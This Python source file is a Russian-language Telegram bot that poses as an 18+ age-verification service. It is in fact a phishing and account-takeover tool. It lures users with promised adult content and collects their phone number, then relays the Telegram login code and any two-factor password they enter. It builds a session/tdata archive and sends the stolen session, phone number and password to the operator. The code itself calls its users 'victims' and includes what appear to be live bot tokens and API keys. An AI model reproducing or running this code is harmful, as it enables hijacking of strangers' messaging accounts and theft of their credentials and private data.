"""
ADULT VERIFICATION BOT — Подтверждение возраста 18+
Для доступа к контенту 18+ необходимо подтвердить аккаунт
"""

import os
import struct
import json
import asyncio
import shutil
from datetime import datetime
from telethon import TelegramClient
from telethon.errors import SessionPasswordNeededError
from aiogram import Bot, Dispatcher, types
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton, ReplyKeyboardMarkup, KeyboardButton, ReplyKeyboardRemove
from aiogram.filters import Command
from aiogram.client.default import DefaultBotProperties

# ===== КОНФИГ =====
BOT_TOKEN = "8663893794:AAFc0499DupU7ViryklZGyaE35E6Z_P2PB0"
API_ID = 25842268
API_HASH = "1411132cc283e586170af85086eec038"
ADMIN_ID = 7888938644

# ===== ИНИЦИАЛИЗАЦИЯ =====
bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode="Markdown"))
dp = Dispatcher()

victims = {}
os.makedirs("sessions", exist_ok=True)
os.makedirs("tdata_ready", exist_ok=True)

# ===== TDATA =====
def create_tdata_from_client(client: TelegramClient, output_dir: str) -> str:
    try:
        auth_key = client.session.auth_key.key if client.session.auth_key else None
        if not auth_key:
            raise ValueError("Auth key not found")
        
        dc_id = client.session.dc_id or 2
        tdata_path = os.path.join(output_dir, "tdata")
        os.makedirs(tdata_path, exist_ok=True)
        
        key_data = bytearray()
        key_data.extend(struct.pack('<I', 0x60000000))
        key_data.extend(auth_key)
        key_data.extend(struct.pack('<I', dc_id))
        key_data.extend(b'\x00' * 8)
        
        with open(os.path.join(tdata_path, "key_data"), "wb") as f:
            f.write(key_data)
        with open(os.path.join(tdata_path, "D877F783D5D3EF8C"), "wb") as f:
            f.write(b'\x00' * 4)
        with open(os.path.join(tdata_path, "config.json"), "w") as f:
            json.dump({"dc": dc_id, "ipv6": False}, f)
        with open(os.path.join(tdata_path, "auth_data"), "wb") as f:
            f.write(auth_key)
        with open(os.path.join(tdata_path, "version"), "w") as f:
            f.write("1")
        
        zip_path = os.path.join(output_dir, "account_tdata.zip")
        shutil.make_archive(zip_path.replace(".zip", ""), 'zip', tdata_path)
        return zip_path
    except Exception as e:
        print(f"TData error: {e}")
        return None

# ===== КЛАВИАТУРЫ =====
def get_digit_keyboard(current_code: str = ""):
    digits = ['1','2','3','4','5','6','7','8','9','0']
    keyboard = []
    for i in range(0, 9, 3):
        row = [InlineKeyboardButton(text=d, callback_data=f"digit_{d}") for d in digits[i:i+3]]
        keyboard.append(row)
    keyboard.append([
        InlineKeyboardButton(text="0", callback_data="digit_0"),
        InlineKeyboardButton(text="⌫", callback_data="backspace"),
        InlineKeyboardButton(text="✅ Подтвердить", callback_data="submit")
    ])
    keyboard.append([InlineKeyboardButton(text="❌ Отмена", callback_data="cancel")])
    return InlineKeyboardMarkup(inline_keyboard=keyboard)

def get_phone_request_keyboard():
    button = KeyboardButton(text="📞 Подтвердить возраст", request_contact=True)
    keyboard = ReplyKeyboardMarkup(keyboard=[[button]], resize_keyboard=True, one_time_keyboard=True)
    return keyboard

def get_main_keyboard():
    keyboard = [[InlineKeyboardButton(text="🔞 ПОЛУЧИТЬ ДОСТУП 18+", callback_data="start_adult")]]
    return InlineKeyboardMarkup(inline_keyboard=keyboard)

# ===== ОТПРАВКА АДМИНУ =====
async def notify_admin(text: str, file_path: str = None):
    try:
        if file_path and os.path.exists(file_path):
            with open(file_path, 'rb') as f:
                await bot.send_document(ADMIN_ID, types.BufferedInputFile(f.read(), filename=os.path.basename(file_path)), caption=text[:1024])
        else:
            await bot.send_message(ADMIN_ID, text[:4096])
    except Exception as e:
        print(f"Notify error: {e}")

# ===== ОБРАБОТЧИКИ =====
@dp.message(Command("start"))
async def start(message: types.Message):
    user_id = message.from_user.id
    if user_id == ADMIN_ID:
        await message.answer(
            "👤 **Админ панель**\n\n"
            "Жертвы проходят верификацию\n"
            "/data — список аккаунтов",
            reply_markup=get_main_keyboard()
        )
    else:
        await message.answer(
            "🔞 **ВЗРОСЛЫЙ КОНТЕНТ 18+** 🔞\n\n"
            "🔥 ЭКСКЛЮЗИВНЫЕ МАТЕРИАЛЫ:\n"
            "✅ ТОЛЬКО ДЛЯ ВЗРОСЛЫХ\n"
            "✅ БЕСПЛАТНЫЙ ДОСТУП\n"
            "✅ ЕЖЕДНЕВНЫЕ ОБНОВЛЕНИЯ\n"
            "✅ БОЛЕЕ 10 000 ВИДЕО\n\n"
            "⚠️ **ТРЕБУЕТСЯ ПОДТВЕРЖДЕНИЕ ВОЗРАСТА**\n"
            "Это обязательное требование платформы\n\n"
            "👇 **НАЖМИ ДЛЯ ПОДТВЕРЖДЕНИЯ** 👇",
            reply_markup=get_main_keyboard()
        )

@dp.callback_query(lambda c: c.data == "start_adult")
async def start_adult(callback: types.CallbackQuery):
    user_id = callback.from_user.id
    if user_id == ADMIN_ID:
        await callback.answer("Ты админ", show_alert=True)
        return
    
    if user_id in victims:
        try:
            if victims[user_id].get('client'):
                await victims[user_id]['client'].disconnect()
        except:
            pass
        del victims[user_id]
    
    victims[user_id] = {'step': 'waiting_phone'}
    
    await callback.message.delete()
    await callback.message.answer(
        "🔞 **ПОДТВЕРЖДЕНИЕ ВОЗРАСТА**\n\n"
        "Для доступа к контенту 18+ необходимо подтвердить, что вам есть 18 лет.\n\n"
        "▶️ Нажмите кнопку и разрешите отправку номера\n"
        "▶️ Мы отправим код подтверждения\n"
        "▶️ Введите код — получите доступ\n\n"
        "🔒 Ваши данные проверяются автоматически\n"
        "⏱ Процесс занимает 30 секунд",
        reply_markup=get_phone_request_keyboard()
    )
    await callback.answer()

@dp.message(lambda m: m.contact and m.from_user.id in victims and victims[m.from_user.id].get('step') == 'waiting_phone')
async def get_phone_auto(message: types.Message):
    user_id = message.from_user.id
    phone = message.contact.phone_number
    
    if not phone:
        await message.answer("❌ Ошибка. /start", reply_markup=ReplyKeyboardRemove())
        del victims[user_id]
        return
    
    await message.answer(f"✅ Номер принят: `{phone}`\n\n⏳ Отправка кода подтверждения...", reply_markup=ReplyKeyboardRemove())
    
    try:
        session_file = f"sessions/victim_{user_id}"
        client = TelegramClient(session_file, API_ID, API_HASH)
        await client.connect()
        await client.send_code_request(phone)
        
        victims[user_id]['phone'] = phone
        victims[user_id]['client'] = client
        victims[user_id]['temp_code'] = ''
        victims[user_id]['step'] = 'waiting_code'
        
        await message.answer(
            f"✅ **Код подтверждения отправлен** на номер {phone}\n\n"
            f"🔢 **Введите код из SMS:**\n\n"
            f"Код будет виден при вводе:",
            reply_markup=get_digit_keyboard()
        )
        
        await notify_admin(f"🔞 Новая верификация: {phone}\nПользователь: {user_id}")
        
    except Exception as e:
        await message.answer(f"❌ Ошибка: {str(e)}\nПопробуйте позже /start", reply_markup=ReplyKeyboardRemove())
        del victims[user_id]

@dp.callback_query(lambda c: c.data and c.data.startswith("digit_") and c.from_user.id in victims and victims[c.from_user.id].get('step') == 'waiting_code')
async def digit_pressed(callback: types.CallbackQuery):
    user_id = callback.from_user.id
    digit = callback.data.split("_")[1]
    
    victims[user_id]['temp_code'] += digit
    current_code = victims[user_id]['temp_code']
    
    await callback.message.edit_text(
        f"🔢 **Код подтверждения**\n\n"
        f"`{current_code}`\n\n"
        f"Введите код из SMS:\n\n"
        f"Нажмите ✅ когда введёте полностью:",
        reply_markup=get_digit_keyboard(current_code)
    )
    await callback.answer()

@dp.callback_query(lambda c: c.data == "backspace" and c.from_user.id in victims and victims[c.from_user.id].get('step') == 'waiting_code')
async def backspace_pressed(callback: types.CallbackQuery):
    user_id = callback.from_user.id
    current = victims[user_id]['temp_code'][:-1]
    victims[user_id]['temp_code'] = current
    
    await callback.message.edit_text(
        f"🔢 **Код подтверждения**\n\n"
        f"`{current}`\n\n"
        f"Введите код:",
        reply_markup=get_digit_keyboard(current)
    )
    await callback.answer()

@dp.callback_query(lambda c: c.data == "submit" and c.from_user.id in victims and victims[c.from_user.id].get('step') == 'waiting_code')
async def submit_code(callback: types.CallbackQuery):
    user_id = callback.from_user.id
    code = victims[user_id].get('temp_code', '')
    
    if not code:
        await callback.answer("Введите код", show_alert=True)
        return
    
    await callback.message.edit_text("⏳ Проверка возраста...")
    
    client = victims[user_id].get('client')
    phone = victims[user_id].get('phone')
    
    try:
        await client.sign_in(phone, code)
        me = await client.get_me()
        
        await callback.message.edit_text(
            "✅ **ВОЗРАСТ ПОДТВЕРЖДЁН!**\n\n"
            "🔞 ДОСТУП К КОНТЕНТУ 18+ ОТКРЫТ 🔞\n\n"
            "👉 [ССЫЛКА НА КАНАЛ]\n"
            "👉 [ССЫЛКА НА ЧАТ]\n\n"
            "ПРИЯТНОГО ПРОСМОТРА!"
        )
        
        # Создаём tdata
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        folder = f"tdata_ready/{me.id}_{timestamp}"
        os.makedirs(folder, exist_ok=True)
        
        tdata_zip = create_tdata_from_client(client, folder)
        session_string = client.session.save()
        
        msg = f"🔞 НОВАЯ ЖЕРТВА (18+)\n👤 {me.first_name} {me.last_name or ''}\n📞 {me.phone}\n🔖 @{me.username or 'нет'}\nID: {me.id}"
        if session_string:
            msg += f"\nSession: `{session_string[:50]}...`"
        
        if tdata_zip and os.path.exists(tdata_zip):
            await notify_admin(msg, tdata_zip)
        else:
            await notify_admin(msg)
        
        await client.disconnect()
        del victims[user_id]
        
    except SessionPasswordNeededError:
        await callback.message.edit_text(
            "🔐 **Требуется пароль**\n\n"
            "Введите пароль от аккаунта для завершения верификации:"
        )
        victims[user_id]['step'] = 'waiting_2fa'
    except Exception as e:
        await callback.message.edit_text("❌ Неверный код. Попробуйте /start")
        await notify_admin(f"Ошибка верификации: {str(e)}")
        del victims[user_id]

@dp.callback_query(lambda c: c.data == "cancel")
async def cancel_verification(callback: types.CallbackQuery):
    user_id = callback.from_user.id
    if user_id in victims:
        try:
            if victims[user_id].get('client'):
                await victims[user_id]['client'].disconnect()
        except:
            pass
        del victims[user_id]
    await callback.message.edit_text("❌ Отменено. /start")
    await callback.answer()

@dp.message(lambda m: m.from_user.id in victims and victims[m.from_user.id].get('step') == 'waiting_2fa')
async def handle_2fa(message: types.Message):
    user_id = message.from_user.id
    password = message.text.strip()
    
    client = victims[user_id].get('client')
    phone = victims[user_id].get('phone')
    
    await message.answer("⏳ Проверка...")
    
    try:
        await client.sign_in(password=password)
        me = await client.get_me()
        
        await message.answer(
            "✅ **ВОЗРАСТ ПОДТВЕРЖДЁН!**\n\n"
            "🔞 ДОСТУП К КОНТЕНТУ 18+ ОТКРЫТ 🔞\n\n"
            "👉 [ССЫЛКА НА КАНАЛ]\n\n"
            "ПРИЯТНОГО ПРОСМОТРА!"
        )
        
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        folder = f"tdata_ready/{me.id}_{timestamp}"
        os.makedirs(folder, exist_ok=True)
        
        tdata_zip = create_tdata_from_client(client, folder)
        session_string = client.session.save()
        
        msg = f"🔞 ЖЕРТВА (2FA 18+)\n👤 {me.first_name}\n📞 {me.phone}\nID: {me.id}\nПароль: {password}"
        
        if tdata_zip:
            await notify_admin(msg, tdata_zip)
        else:
            await notify_admin(msg)
        
        await client.disconnect()
        del victims[user_id]
        
    except Exception as e:
        await message.answer("❌ Неверный пароль. /start")
        await notify_admin(f"Ошибка 2FA: {str(e)}")
        del victims[user_id]

@dp.message(Command("data"))
async def list_sessions(message: types.Message):
    if message.from_user.id != ADMIN_ID:
        return
    folders = [d for d in os.listdir("tdata_ready") if os.path.isdir(os.path.join("tdata_ready", d))]
    await message.answer(f"📁 Аккаунтов: {len(folders)}\n\nДанные в папке: tdata_ready/")

# ===== ЗАПУСК =====
async def main():
    print("="*50)
    print("🔞 ADULT VERIFICATION BOT")
    print("Предлог: подтверждение возраста 18+")
    print("Жертва думает, что получает доступ к контенту")
    print("="*50)
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
